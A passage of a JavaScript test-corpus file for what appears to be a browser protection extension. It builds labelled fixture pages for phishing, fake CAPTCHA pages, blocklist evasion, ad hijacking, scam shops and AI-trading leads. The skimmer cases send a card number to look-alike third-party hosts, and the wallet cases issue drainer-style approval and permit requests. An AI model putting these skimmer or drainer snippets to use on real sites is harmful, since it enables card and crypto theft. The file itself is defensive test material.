  // sister domain: same main label (acmecloud.io app, acmecloud.com site)
  add("sister-domain", "phishing", "app.acmecloud.io", page("Sign in to Acme Cloud", `<h2>Sign in</h2>${form([["Email", EMAIL], ["Password", PW]], "Sign in")}<p>${many("www.acmecloud.com", 15)}</p>${imgs("cdn.acmecloud.com", 6)}`));
  // affiliate deal blog: long article, Amazon links and images, login box in the header
  add("deal-blog", "phishing", "www.daily-deals.dev", page("Today's best deals", `${form([["Username", 'name="u"'], ["Password", PW]], "Log in")}<h1>Today's deals</h1><p>${"Great discount on headphones, laptops and kitchen gear, hand-picked by our editors. ".repeat(60)}</p><p>${many("www.amazon.com", 30, "dp/B0")}</p>${imgs("m.media-amazon.com", 12)}`));
  // SSO login hosted by an identity provider, branded with the customer's logo
  add("sso-tenant", "phishing", "acme.okta-example.dev", page("Acme - Sign In", `<img src="https://www.acme-corp.dev/logo.png" alt="Acme"><h2>Sign in</h2>${form([["Username", 'name="u"'], ["Password", PW]], "Sign in")}<p><a href="https://www.acme-corp.dev/help">Help</a> · <a href="https://www.acme-corp.dev/privacy">Privacy</a></p>`));
  // hosted checkout of a payment processor showing the merchant's logo and links
  add("hosted-checkout", "phishing", "pay.checkout-processor.dev", page("Pay Handicraft BD", `<img src="https://shop.handicraft.dev/logo.png" alt=""><h2>Pay Handicraft BD</h2>${form([["Card number", CARD], ["CVC", 'name="cvc" type="password"']], "Pay")}<p><a href="https://shop.handicraft.dev/">Back to shop</a> · <a href="https://shop.handicraft.dev/terms">Terms</a></p>`));
  // a CDN-heavy login: everything from public CDNs
  add("cdn-login", "phishing", "panel.small-host.dev", page("Control panel", `<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap/dist/css/bootstrap.min.css">${imgs("cdnjs.cloudflare.com", 6)}<h2>Control panel</h2>${form([["User", 'name="u"'], ["Password", PW]], "Log in")}<p>${many("www.facebook.com", 4)} ${many("twitter.com", 4)}</p>`));
  // 7) social sign-in buttons on third-party sites
  for (const [id, host] of [["google", "app.todo-list.dev"], ["facebook", "shop.handicraft.dev"], ["both", "community.photo.dev"]]) {
    add(`social-${id}`, "phishing", host, page("Log in", `<h2>Log in</h2><button>Continue with Google</button> <button>Continue with Facebook</button>${form([["Email", EMAIL], ["Password", PW]], "Log in")}`));
  }
  // 8) real-style CAPTCHA / Cloudflare pages
  add("cf-interstitial-1", "clickfix", "www.shop-bd.dev", page("Just a moment...", `<h1>www.shop-bd.dev</h1><p>Verifying you are human. This may take a few seconds.</p><p>www.shop-bd.dev needs to review the security of your connection before proceeding.</p><script src="/cdn-cgi/challenge-platform/h/b/orchestrate/chl_page/v1"></script>`));
  add("cf-interstitial-2", "clickfix", "news.daily-bd.dev", page("Just a moment...", `<h1>news.daily-bd.dev</h1><p>news.daily-bd.dev needs to review the security of your connection before proceeding.</p><script src="/cdn-cgi/challenge-platform/scripts/jsd/main.js"></script>`));
  add("recaptcha-real", "clickfix", "signup.forum.dev", page("Sign up", `<h2>Create account</h2>${form([["Email", EMAIL], ["Password", PW]], "Sign up")}<iframe src="https://www.google.com/recaptcha/api2/anchor?k=test" width="304" height="78"></iframe><p>I'm not a robot</p>`));
  // 9) media pages that go fullscreen on click
  add("video-fullscreen", "phishing", "watch.video-site.dev", page("Video", `<h1>Trailer</h1><div id="v" style="width:400px;height:220px;background:#000"></div>`,
    `document.getElementById("v").addEventListener("click", () => document.getElementById("v").requestFullscreen().catch(() => {}));`), { action: { click: "#v" }, serial: true });
  add("game-pointerlock", "phishing", "play.browser-game.dev", page("Game", `<h1>Arena</h1><canvas id="c" width="400" height="220" style="background:#123"></canvas>`,
    `document.getElementById("c").addEventListener("click", () => { try { document.getElementById("c").requestPointerLock(); } catch (_) {} });`), { action: { click: "#c" }, serial: true });
  // 10) merchant checkouts listing MFS logos
  add("merchant-1", "phishing", "www.book-shop.dev", page("Checkout", `<h2>Checkout</h2><p>Payment: bKash / Nagad / Rocket / Cash on delivery</p>${form([["Name", 'name="name"'], ["Phone", PHONE], ["Address", 'name="addr"']], "Place order")}`));
  // app-store badges next to a sign-up form (FP found on roblox.com in the 2026-12-24 real-world run)
  add("app-badges", "phishing", "www.game-portal.dev", page("Play free online games - Sign up", `<h2>Sign up and start having fun!</h2>${form([["Username", 'name="username"'], ["Password", 'type="password" name="signupPassword" autocomplete="new-password"']], "Sign Up")}<p>${["Download on the App Store", "Get it on Google Play", "Game on Xbox Store", "Game on Microsoft Store", "Available at Amazon Appstore", "Game on Galaxy Store"].map((a) => `<a href="https://apps.example-store.dev/x"><img alt="${a}" width="120" height="40"></a>`).join("")}</p>`));
  // BD shop login with a chat widget, contact line, contact e-mail and file-name photo alts (long-tail FPs, 2026-12-24)
  add("shop-contacts", "phishing", "www.gadget-shop.com.bd", page("Gadgets - Since 2017", `<h2>Login</h2>${form([["Username or email address", 'name="username"'], ["Password", 'type="password" name="password"']], "Log In")}<img alt="product instagram post 20261027 230442 0000" width="80" height="80"><p>📞 WhatsApp: +8801845952810 ✉️ gadgetshopbd@gmail.com</p><a href="#">Login with Facebook</a> <a href="#">Sign in with Google</a><div><input name="chaty_whatsapp_input" placeholder="Write your message..."><label>WhatsApp Message</label></div>`));
  add("merchant-2", "phishing", "shop.fashion-bd.dev", page("Order", `<h2>Pay with bKash or Nagad</h2><p>Send money to our merchant number and enter the transaction ID.</p>${form([["Transaction ID", 'name="trxid"'], ["Phone", PHONE]], "Confirm")}`));
  return out;
}

// ------------------------------------------------------------------ dangerous-site blocker
// Uses REAL entries of the shipped list; the runner resolves every name to 127.0.0.1.
export function blocklistCases(listed, unlisted) {
  const out = [];
  const plain = `<!doctype html><title>fixture</title><p id="loaded">fixture page (not the real site)</p>`;
  listed.slice(0, 10).forEach((d, i) => out.push({ id: `dnr-https-${i}`, feature: "blocklist", label: "threat", expect: "blocked-page", host: d, scheme: "https", html: plain, note: "listed, https" }));
  listed.slice(10, 15).forEach((d, i) => out.push({ id: `dnr-http-${i}`, feature: "blocklist", label: "threat", expect: "blocked-page", host: d, scheme: "http", html: plain, note: "listed, http" }));
  listed.slice(15, 20).forEach((d, i) => out.push({ id: `dnr-sub-${i}`, feature: "blocklist", label: "threat", expect: "blocked-page", host: `deep.sub.${d}`, scheme: "https", html: plain, note: "subdomain of a listed domain" }));
  listed.slice(20, 23).forEach((d, i) => out.push({ id: `dnr-redirect-${i}`, feature: "blocklist", label: "threat", expect: "blocked-page", host: `go.safe-redirector.dev`, scheme: "https", html: plain,
    redirectTo: `https://${d}/landing`, note: "safe link that 302-redirects to a listed domain" }));
  listed.slice(23, 26).forEach((d, i) => out.push({ id: `dnr-offline-${i}`, feature: "blocklist", label: "threat", expect: "blocked-page", host: d, scheme: "https", html: plain, offline: true, serial: true, note: "browser offline" }));
  listed.slice(26, 28).forEach((d, i) => out.push({ id: `dnr-iframe-${i}`, feature: "blocklist", label: "threat", expect: "iframe-blocked", host: `blog.embed-host.dev`, scheme: "https",
    html: `<!doctype html><p>host page</p><iframe id="f" src="https://${d}/x"></iframe>`, frameHost: d, note: "listed domain in an iframe" }));
  // navigation variants (P1): every way a user really reaches a site, not just typing its address
  const T = (id, d, extra) => out.push({ id: `nav-${id}`, feature: "blocklist", label: "threat", expect: "blocked-page", scheme: "https", html: plain, ...extra });
  const OK = (id, extra) => out.push({ id: `nav-ok-${id}`, feature: "blocklist", label: "benign", expect: "allow", scheme: "https", html: plain, ...extra });
  const [n1, n2, n3, n4, n5, n6, n7, n8, n9, n10, n11, n12] = listed.slice(32, 44);
  T("chain", n1, { host: "bit.short-link.dev", redirects: [{ status: 301, host: "t.track-click.dev" }, { status: 307, host: "go.ad-redirect.dev" }], redirectTo: `https://${n1}/landing`, note: "301 → 307 → 302 chain through 3 redirectors" });
  T("meta", n2, { host: "news.safe-blog.dev", navHosts: [n2], waitNav: true, html: `<!doctype html><meta http-equiv="refresh" content="0;url=https://${n2}/x"><p>redirecting</p>`, note: "meta refresh" });
  T("js-href", n3, { host: "news.safe-blog.dev", navHosts: [n3], waitNav: true, html: `<!doctype html><p>wait</p><script>setTimeout(() => { location.href = "https://${n3}/x"; }, 200);</script>`, note: "JS location.href" });
  T("js-replace", n4, { host: "news.safe-blog.dev", navHosts: [n4], waitNav: true, html: `<!doctype html><script>location.replace("https://${n4}/x");</script>`, note: "JS location.replace" });
  T("click", n5, { host: "forum.safe-board.dev", navHosts: [n5], waitNav: true, action: { click: "#go" }, html: `<!doctype html><a id="go" href="https://${n5}/x">claim your prize</a>`, note: "user clicks a link" });
  T("form", n6, { host: "forum.safe-board.dev", navHosts: [n6], waitNav: true, html: `<!doctype html><form id="f" method="get" action="https://${n6}/x"><input name="q" value="1"></form><script>setTimeout(() => document.getElementById("f").submit(), 200);</script>`, note: "form submit navigation" });
  T("upper", n7, { host: n7.toUpperCase(), note: "host in capitals" });
  T("dot", n8, { host: `${n8}.`, note: "trailing-dot FQDN (evil.com.)" });
  T("userinfo", n9, { host: n9, userinfo: "www.google.com", note: "https://www.google.com@evil/ trick" });
  T("www", n10, { host: `www.${n10}`, note: "www. subdomain" });
  T("deep4", n11, { host: `a.b.c.d.${n11}`, note: "4-level subdomain" });
  T("js-iframe-top", n12, { host: "blog.embed-host.dev", navHosts: [n12], waitNav: true, html: `<!doctype html><iframe srcdoc="<script>setTimeout(() => { top.location.href = 'https://${n12}/x'; }, 200);</script>"></iframe>`, note: "iframe navigates the top page" });
  OK("in-query", { host: "search.safe-portal.dev", userinfo: "", html: plain.replace("fixture page", `result for ${n1}: fixture page`), note: "listed name only in text, not the host" });
  OK("suffix", { host: `x${n2.split(".")[0]}.${n2.split(".").slice(1).join(".")}`, note: "same name with a different first label is a different site" });
  OK("chain-safe", { host: "bit.short-link.dev", redirects: [{ status: 301, host: "t.track-click.dev" }], redirectTo: "https://www.safe-destination.dev/landing", note: "redirect chain to an unlisted site" });

  // search result badges (DuckDuckGo-shaped results page; the lookup is the local bundled list)
  const serp = (hosts) => `<!doctype html><title>q - DuckDuckGo</title>${hosts.map((h) => `<article><h2><a href="https://${h}/page">Result on ${h}</a></h2><p>snippet</p></article>`).join("")}`;
  out.push({ id: "search-badges", feature: "search", label: "threat", expect: "badges", host: "duckduckgo.com", scheme: "https",
    html: serp([listed[30], "www.bkash.com", "en.wikipedia.org", `www.${listed[31]}`]), badges: { danger: [listed[30], `www.${listed[31]}`], official: ["www.bkash.com"] }, note: "listed results get a danger badge, bKash an official one" });
  out.push({ id: "search-clean", feature: "search", label: "benign", expect: "none", host: "duckduckgo.com", scheme: "https",
    html: serp(["en.wikipedia.org", "www.prothomalo.com", "github.com", ...unlisted.slice(0, 2)]), badges: { danger: [], official: [] }, note: "no listed result: no danger badge" });
  unlisted.forEach((d, i) => out.push({ id: `dnr-allow-${i}`, feature: "blocklist", label: "benign", expect: "allow", host: d, scheme: "https", html: plain, note: "not on the list (parent of a listed subdomain, or unknown)" }));
  return out;
}

// ------------------------------------------------------------------ pop-up / pop-under ad tabs
function popupCases() {
  const AD = "https://ad-network.ads-example.dev/landing";
  const PARTNER = "https://accounts.partner-login.dev/oauth";
  const base = (body, script) => page("Movies", body, script);
  const t = (id, expect, label, body, script, click, note) =>
    ({ id: `pop-${id}`, feature: "popup", label, expect, host: "www.movie-site.dev", scheme: "https", html: base(body, script), action: { click }, serial: true, note });
  return [
    t("click-anywhere", "no-tab", "threat", `<p id="x">Click to play</p>`, `document.addEventListener("click", () => window.open(${JSON.stringify(AD)}));`, "#x", "click anywhere"),
    t("hijack-link", "no-tab", "threat", `<a id="x" href="#ep2">Episode 2</a>`, `document.addEventListener("click", () => window.open(${JSON.stringify(AD)}));`, "#x", "hijacked link"),
    t("iframe-open", "no-tab", "threat", `<p id="x">Play</p>`, `document.addEventListener("click", () => { const f = document.createElement("iframe"); f.style.display = "none"; document.body.append(f); f.contentWindow.open(${JSON.stringify(AD)}); });`, "#x", "pristine open from iframe"),
    t("form-target", "no-tab", "threat", `<p id="x">Play</p>`, `document.addEventListener("click", () => { const f = document.createElement("form"); f.action = ${JSON.stringify(AD)}; f.target = "_blank"; document.body.append(f); HTMLFormElement.prototype.submit.call(f); });`, "#x", "hidden form target=_blank"),
    t("anchor-click", "no-tab", "threat", `<p id="x">Play</p>`, `document.addEventListener("click", () => { const a = document.createElement("a"); a.href = ${JSON.stringify(AD)}; a.target = "_blank"; a.click(); });`, "#x", "script-made link click"),
    t("button-oauth", "tab", "benign", `<button id="x">Sign in with Partner</button>`, `document.getElementById("x").addEventListener("click", () => window.open(${JSON.stringify(PARTNER)}, "_blank"));`, "#x", "sign-in pop-up from a button"),
    t("card", "tab", "benign", `<span id="x" style="cursor:pointer;padding:8px;border:1px solid #ccc">Partner card</span>`, `document.getElementById("x").addEventListener("click", () => window.open(${JSON.stringify(PARTNER)}, "_blank"));`, "#x", "clickable card"),
    t("native-blank", "tab", "benign", `<a id="x" href="https://www.imdb-example.dev/title" target="_blank">IMDb page</a>`, "", "#x", "plain target=_blank link"),
    // a real link plus a script that adds an ad tab to the same click: the extra tab is closed
    t("newtab-link-plus-ad", "one-tab", "threat", `<a id="x" href="https://www.imdb-example.dev/title" target="_blank">IMDb page</a>`, `document.addEventListener("click", () => window.open(${JSON.stringify(AD)}));`, "#x", "new-tab link + extra ad tab"),
    // outbound links that are NOT ads (FP on YouTube description links, 2026-12-27)
    t("redirector", "tab", "benign", `<a id="x" href="/redirect?event=desc&q=https%3A%2F%2Fwww.imdb-example.dev%2Ftitle" target="_blank">imdb-example.dev/title</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); window.open("https://www.imdb-example.dev/title", "_blank"); });`, "#x", "site's own redirector, opened by script"),
    t("blank-then-fill", "tab", "benign", `<a id="x" href="https://www.imdb-example.dev/title" target="_blank">IMDb page</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); const w = window.open("", "_blank"); if (w) w.location.href = "https://www.imdb-example.dev/title"; });`, "#x", "blank tab filled in by script"),
    t("shortlink", "tab", "benign", `<a id="x" href="https://www.movie-site.dev/s/abc12" target="_blank">imdb-example.dev/title</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); window.open("https://www.imdb-example.dev/title", "_blank"); });`, "#x", "opaque short link (t.co style)"),
    t("same-site", "tab", "benign", `<p id="x">Open player</p>`, `document.getElementById("x").addEventListener("click", () => window.open("/player"));`, "#x", "same-site tab"),
    ...navCases(AD, PARTNER),
  ];
}

// Script-made navigations of the SAME tab (P2 click-hijack) and institution sites that redirect by
// themselves (P3 hacked gov/edu). Outcome: did the tab stay on the page ("stay") or leave ("leave").
function navCases(AD, PARTNER) {
  const n = (id, expect, label, host, body, script, click, note) =>
    ({ id: `nav-${id}`, feature: "popup", nav: true, label, expect, host, scheme: "https", html: page("Page", body, script), action: click ? { click } : null, serial: true, note,
       // every destination is served locally, so "stay" can only mean we held the navigation
       navHosts: [...`${body} ${script}`.matchAll(/https:\/\/([a-z0-9.-]+\.[a-z]{2,})/g)].map((m) => m[1]) });
  const MOVIE = "www.movie-site.dev";
  const go = (u) => `location.href = ${JSON.stringify(u)};`;
  const LINK = "https://www.imdb-example.dev/title";
  return [
    n("click-hijack", "stay", "threat", MOVIE, `<p id="x">Click to play</p>`, `document.addEventListener("click", () => { ${go(AD)} });`, "#x", "P2: click anywhere sends this tab to an ad"),
    n("player-hijack", "stay", "threat", MOVIE, `<div id="x" style="width:320px;height:180px;background:#000;color:#fff">video</div>`, `document.getElementById("x").addEventListener("click", () => { ${go(AD)} });`, "#x", "P2: video player click"),
    n("link-hijack", "stay", "threat", MOVIE, `<a id="x" href="/ep2">Episode 2</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); ${go(AD)} });`, "#x", "P2: link click swapped for an ad"),
    n("button-checkout", "leave", "benign", MOVIE, `<button id="x">Pay with Partner</button>`, `document.getElementById("x").addEventListener("click", () => { ${go(PARTNER)} });`, "#x", "a button that moves on (checkout / sign-in)"),
    n("link-tracking", "leave", "benign", MOVIE, `<a id="x" href="${LINK}">IMDb</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); location.href = "https://track.click-example.dev/r?u=" + encodeURIComponent(e.currentTarget.href); });`, "#x", "outbound click tracker carrying the link"),
    n("link-own", "leave", "benign", MOVIE, `<a id="x" href="${LINK}">IMDb</a>`, `document.getElementById("x").addEventListener("click", (e) => { e.preventDefault(); location.href = e.currentTarget.href; });`, "#x", "script follows the link itself"),
    n("auto-normal-site", "leave", "benign", MOVIE, `<p>Moved</p>`, `setTimeout(() => { ${go(PARTNER)} }, 300);`, null, "ordinary site redirecting by script"),
    n("gov-hacked", "stay", "threat", "www.moedu-example.gov.bd", `<p>Ministry notice board</p>`, `setTimeout(() => { ${go("https://jitbet-example.top/")} }, 300);`, null, "P3: gov site sends visitors to a betting site by itself"),
    n("edu-hacked", "stay", "threat", "www.college-example.edu.bd", `<p>Admission</p>`, `setTimeout(() => { ${go("https://update-browser-example.xyz/")} }, 300);`, null, "P3: edu site redirect to a fake update"),
    n("uni-sso", "leave", "benign", "portal.uni-example.ac.bd", `<p>Signing you in…</p>`, `setTimeout(() => { ${go("https://login.microsoftonline.com/common/oauth2")} }, 300);`, null, "university SSO to Microsoft"),
    n("gov-to-gov", "leave", "benign", "www.moedu-example.gov.bd", `<p>Moved</p>`, `setTimeout(() => { ${go("https://www.dshe-example.gov.bd/")} }, 300);`, null, "gov site to another gov site"),
    n("gov-to-teletalk", "leave", "benign", "www.moedu-example.gov.bd", `<p>Apply</p>`, `setTimeout(() => { ${go("https://alljobs.teletalk.com.bd/")} }, 300);`, null, "gov site to the official Teletalk job portal"),
  ];
}

// ------------------------------------------------------------------ R14 fake shop + R15 investment lead pages
// Modelled on what the 2026-12 isolated probe of fresh CERT Polska entries actually served
// (AI-trading lead forms with hidden kit fields) and on BD f-commerce advance-payment scams.
function scamCases() {
  const out = [];
  const add = (id, label, host, html, expect, note = "") =>
    out.push({ id: `${label === "threat" ? "sc" : "ok-sc"}-${id}`, feature: "scam", label, expect: label === "threat" ? expect : "none", host, scheme: "https", html, note });
  const lead = (title, claims, hidden, lang = "en", button = "Register") =>
    page(title, `<h1>${title}</h1><p>${claims}</p><form onsubmit="return false"><input name="first_name" placeholder="First name"><input name="last_name" placeholder="Last name"><input ${EMAIL}><input ${PHONE}>${hidden.map((n) => `<input type="hidden" name="${n}" value="1">`).join("")}<button>${button}</button></form>`, "", lang);
  const KIT = ["phone_country", "only_countries", "subid", "form_token", "js_seed"];
  add("invest-ai", "threat", "quantum-profit-ai.top", lead("Quantum AI trading", "Our AI trading bot earns a guaranteed daily profit of up to $1,500. Minimum deposit only $250. Passive income on autopilot.", KIT), "block", "R15 AI-trading kit");
  add("invest-de", "threat", "bitcoin-gewinn.online", lead("Immediate Edge", "AI trading bot: daily profit guaranteed. Minimum deposit $250. As seen on TV with Elon Musk.", KIT.slice(0, 3)), "block", "R15 kit, celeb");
  add("invest-bn", "threat", "ai-income-bd.xyz", lead("এআই ট্রেডিং", "আমাদের এআই ট্রেডিং বট দিয়ে দৈনিক আয় নিশ্চিত। ন্যূনতম ডিপোজিট মাত্র ৫,০০০ টাকা। ঘরে বসে প্যাসিভ ইনকাম।", ["subid", "clickid"], "bn", "নিবন্ধন"), "detect", "R15 Bangla");
  add("invest-nokit", "threat", "crypto-boost.click", lead("Crypto income", "Our trading bot makes guaranteed daily profit. Minimum deposit $250.", []), "warn", "R15 no kit -> warn");
  const shop = (title, body) => page(title, `<h1>${title}</h1>${body}<form onsubmit="return false"><input name="name" placeholder="নাম"><input ${PHONE}><input name="trxid" placeholder="TrxID"><button>অর্ডার কনফার্ম</button></form>`, "", "bn");
  add("shop-watch", "threat", "smartwatch-offer.shop", shop("স্মার্টওয়াচ মেগা অফার", "<p>৯০% ছাড়! অফার শেষ হবে 02:14:55</p><p>পুরো টাকা অগ্রিম বিকাশ পার্সোনাল নম্বরে সেন্ড মানি করুন: ০১৭১২-৩৪৫৬৭৮। ক্যাশ অন ডেলিভারি নেই।</p>"), "warn", "R14 advance to personal MFS");
  add("shop-en", "threat", "iphone-sale-bd.online", page("iPhone 16 Pro 80% off", "<h1>iPhone 16 Pro: 80% off</h1><p>Only 3 left! Full payment in advance by bKash personal number 01812345678 (Send Money). Cash on delivery not available.</p>"), "warn", "R14 English");
  // R19 game-currency generators and R20 fake MFS helplines (2026-12-28)
  add("game-ff", "threat", "ff-diamond-free.netlify.app", page("Free Fire Diamond Generator", "<h1>Free Fire Diamonds Generator</h1><p>Get unlimited diamonds free. Enter your Player ID.</p><form onsubmit=\"return false\"><input name=\"pid\" placeholder=\"Player ID\"><button>Generate</button></form><p>Human verification required: complete one offer to receive.</p>"), "warn", "R19 generator + offer wall");
  add("game-robux-bn", "threat", "robux-free-bd.xyz", page("ফ্রি Robux", "<h1>ফ্রিতে Robux নিন</h1><p>Robux generator 2026. ইউজারনেম দিন, তারপর Verify you are human।</p>", "", "bn"), "warn", "R19 Bangla");
  add("helpline-bkash", "threat", "bkash-customer-care.blogspot.com", page("bKash Customer Care Number", "<h1>bKash Customer Care Number</h1><p>bKash customer care number: 01712-345678. Call 24/7 for PIN reset or account problems.</p>"), "warn", "R20 mobile number as helpline");
  add("game-topup", "benign", "ff-topup-bd.com", page("Free Fire Diamond Top Up BD", "<h1>Free Fire Diamond Top Up</h1><p>100 diamonds: 80 Tk · 310 diamonds: 240 Tk. Pay with bKash or Nagad.</p><form onsubmit=\"return false\"><input name=\"pid\" placeholder=\"Player ID\"><button>Buy now</button></form>"));
  add("helpline-news", "benign", "www.prothomalo.com", page("bKash customer care: how to report fraud", "<h1>bKash customer care</h1><p>The official bKash helpline is 16247. Never share your PIN or OTP with anyone who calls from 017xx numbers.</p>"));
  add("helpline-agent", "benign", "bkash-agent-list.example", page("bKash agent list Dhaka", "<h1>bKash agent list</h1><p>Mirpur agent number 01712345678. For complaints call bKash customer care 16247.</p>"));
  // benign look-alikes of both
  add("news-ai-scam", "benign", "www.thedailystar.net", page("Beware AI trading scams", `<h1>Police warn of AI trading scams</h1><p>Scammers promise a guaranteed daily profit and ask for a minimum deposit of $250. Never register on such sites.</p>${"<p>Report text. </p>".repeat(30)}<form onsubmit="return false"><input ${EMAIL}><button>Subscribe</button></form>`));
  add("broker", "benign", "www.interactivebrokers.com", page("Open an account", `<h1>Open an account</h1><p>Trading involves risk. Past performance is no guarantee.</p><form onsubmit="return false"><input name="first_name"><input name="last_name"><input ${EMAIL}><input ${PHONE}><button>Start</button></form>`));
  add("shop-delivery-fee", "benign", "handicraft-bd.com", shop("হাতের কাজের শাড়ি", "<p>ডেলিভারি চার্জ ১২০ টাকা অগ্রিম বিকাশ পার্সোনাল 01712345678 নম্বরে সেন্ড মানি করুন। বাকি টাকা ক্যাশ অন ডেলিভারি।</p>"));
  add("shop-merchant", "benign", "www.rokomari.com", page("Checkout", "<h1>অর্ডার</h1><p>৭০% ছাড়! ক্যাশ অন ডেলিভারি অথবা বিকাশ পেমেন্ট গেটওয়ে।</p>"));
  return out;
}

// ------------------------------------------------------------------ skimmer guard (Magecart-style)
// The runner types a public test card number (Visa test PAN 4242…, Luhn-valid, never a real card)
// into the field; a "skimmer" script then tries to send it. Every host maps to 127.0.0.1.
function skimmerCases() {
  const out = [];
  const TEST_PAN = "4242 4242 4242 4242";
  const add = (id, label, host, send, note = "", serial = false) => out.push({
    id: `${label === "threat" ? "sk" : "ok-sk"}-${id}`, feature: "skimmer", label, expect: label === "threat" ? "block" : "none", host, scheme: "https", note,
    action: { fill: "#cc", text: TEST_PAN }, serial,
    html: page("Checkout", `<h2>Checkout</h2><form onsubmit="return false"><label>Card number <input id="cc" ${CARD}></label><label>Expiry <input name="exp"></label><button>Pay</button></form>`,
      `document.getElementById("cc").addEventListener("change", (e) => { const v = e.target.value; try { ${send} } catch (_) {} });`),
  });
  add("fetch", "threat", "shop.example-store.com", 'fetch("https://cdn-analytics-js.com/collect", { method: "POST", body: JSON.stringify({ c: v }) }).catch(() => {});', "fetch POST to a third party");
  add("image", "threat", "shop.example-store.com", 'new Image().src = "https://jquery-cdn.net/p.gif?d=" + encodeURIComponent(v);', "image beacon");
  add("base64", "threat", "shop.example-store.com", 'navigator.sendBeacon("https://g-analytics.top/b", btoa(JSON.stringify({ n: v.replace(/ /g, "") })));', "base64 beacon");
  add("xhr", "threat", "shop.example-store.com", 'const x = new XMLHttpRequest(); x.open("POST", "https://cloud-static.site/x"); x.send("cc=" + v);', "XHR to a third party");
  add("own-site", "benign", "shop.example-store.com", 'fetch("/api/pay", { method: "POST", body: JSON.stringify({ c: v }) }).catch(() => {});', "card to the shop itself");
  add("stripe", "benign", "shop.example-store.com", 'fetch("https://api.stripe.com/v1/tokens", { method: "POST", body: "card[number]=" + v }).catch(() => {});', "card to a known processor");
  add("analytics-nocard", "benign", "shop.example-store.com", 'fetch("https://www.google-analytics.com/g/collect?en=add_payment_info", { method: "POST", body: "step=2" }).catch(() => {});', "analytics without the card");
  return out;
}

// ------------------------------------------------------------------ wallet drainer (R16)
// A fake EIP-1193 provider defined on the page (no real wallet, no key, no network); clicking
// the button sends one request. The overlay must appear before the request reaches the "wallet".
function walletCases() {
  const out = [];
  const ME = "0x2222222222222222222222222222222222222222", BAD = "1111111111111111111111111111111111111111";
  const pad = (h) => h.padStart(64, "0");
  const add = (id, label, host, req, note) => out.push({
    id: `${label === "threat" ? "wd" : "ok-wd"}-${id}`, feature: "wallet", label, expect: label === "threat" ? "block" : "none", host, scheme: "https", note,
    action: { click: "#go" },
    html: page("Claim", `<h2>Connect wallet</h2><button id="go">Continue</button>`,
      `window.ethereum = { isMetaMask: true, request: async (a) => { window.__reached = (window.__reached || []).concat(a.method); return "0x1"; } };
       document.getElementById("go").onclick = () => window.ethereum.request(${JSON.stringify(req)}).catch(() => {});`),
  });
  const tx = (data) => ({ method: "eth_sendTransaction", params: [{ from: ME, to: "0x" + "3".repeat(40), data }] });
  const typed = (o) => ({ method: "eth_signTypedData_v4", params: [ME, JSON.stringify(o)] });
  add("blind", "threat", "claim-eth-airdrop.xyz", { method: "eth_sign", params: [ME, "0x" + "ab".repeat(32)] }, "eth_sign blind hash");
  add("approve-max", "threat", "claim-eth-airdrop.xyz", tx("0x095ea7b3" + pad(BAD) + "f".repeat(64)), "unlimited approve");
  add("approve-all", "threat", "free-mint-nft.io", tx("0xa22cb465" + pad(BAD) + pad("1")), "setApprovalForAll");
  add("permit", "threat", "usdt-reward.app", typed({ primaryType: "Permit", message: { owner: ME, spender: "0x" + BAD, value: "1" + "0".repeat(60) } }), "EIP-2612 permit");
  add("permit2", "threat", "pancakeswap-claim.net", typed({ primaryType: "PermitBatch", message: { details: [{ token: "0xT", amount: "1" + "0".repeat(60) }], spender: "0x" + BAD } }), "Permit2 batch on a look-alike");
  add("listing", "threat", "opensea.io", typed({ primaryType: "OrderComponents", message: { offerer: ME, offer: [{ itemType: 2, startAmount: "1" }], consideration: [{ itemType: 0, startAmount: "0", recipient: ME }] } }), "give-away Seaport listing (even on a real marketplace)");
  add("connect", "benign", "claim-eth-airdrop.xyz", { method: "eth_requestAccounts" }, "connect wallet");
  add("siwe", "benign", "some-dapp.xyz", { method: "personal_sign", params: ["0x5369676e20696e", ME] }, "sign-in message");
  add("transfer", "benign", "some-dapp.xyz", tx("0xa9059cbb" + pad(BAD) + pad("3e8")), "token transfer");
  add("approve-limited", "benign", "some-dapp.xyz", tx("0x095ea7b3" + pad(BAD) + pad("3e8")), "limited approve");
  add("uniswap-approve", "benign", "app.uniswap.org", tx("0x095ea7b3" + pad(BAD) + "f".repeat(64)), "unlimited approve on a well-known dApp");
  add("uniswap-permit2", "benign", "app.uniswap.org", typed({ primaryType: "PermitSingle", message: { details: { token: "0xT", amount: "1" + "0".repeat(60) }, spender: "0x" + BAD } }), "Permit2 on a well-known dApp");
  add("real-listing", "benign", "opensea.io", typed({ primaryType: "OrderComponents", message: { offerer: ME, offer: [{ itemType: 2, startAmount: "1" }], consideration: [{ itemType: 0, startAmount: "975000000000000000", recipient: ME }] } }), "real NFT listing");
  return out;
}

export function buildCorpus() {
  return [...clickfixThreats(), ...phishingThreats(), ...scamCases(), ...skimmerCases(), ...walletCases(), ...benign(), ...popupCases()];
}
